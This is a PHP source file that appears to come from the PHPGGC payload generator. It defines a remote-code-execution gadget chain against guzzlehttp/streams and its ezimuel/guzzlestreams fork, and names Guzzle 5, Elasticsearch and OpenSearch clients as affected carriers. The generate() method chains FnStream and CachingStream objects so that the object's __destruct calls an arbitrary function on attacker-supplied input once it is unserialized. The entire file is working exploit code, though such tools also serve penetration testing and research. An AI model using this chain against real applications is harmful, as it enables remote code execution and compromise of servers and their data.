<?php

namespace GadgetChain\GuzzleStreams;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '3.0.0 <= 4.1.0+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'guzzlehttp/streams 3.0.0 and its fork ezimuel/guzzlestreams 3.0.0 to 4.1.0. One of the two is installed with Guzzle 5, with the Elasticsearch client 2.0.0 to 7.17.3 and with the OpenSearch client 1.0.0 to 2.7.1.';

    public function generate(array $parameters)
    {
        $empty = new \GuzzleHttp\Stream\BufferStream('');
        $sink = new \GuzzleHttp\Stream\FnStream([
            'eof' => [$empty, 'eof'],
            'read' => [$empty, 'read'],
            'write' => $parameters['function'],
        ]);
        $source = new \GuzzleHttp\Stream\BufferStream($parameters['parameter']);
        $cache = new \GuzzleHttp\Stream\CachingStream($sink, $source);

        return new \GuzzleHttp\Stream\FnStream([
            'close' => [$cache, 'getContents'],
        ]);
    }
}
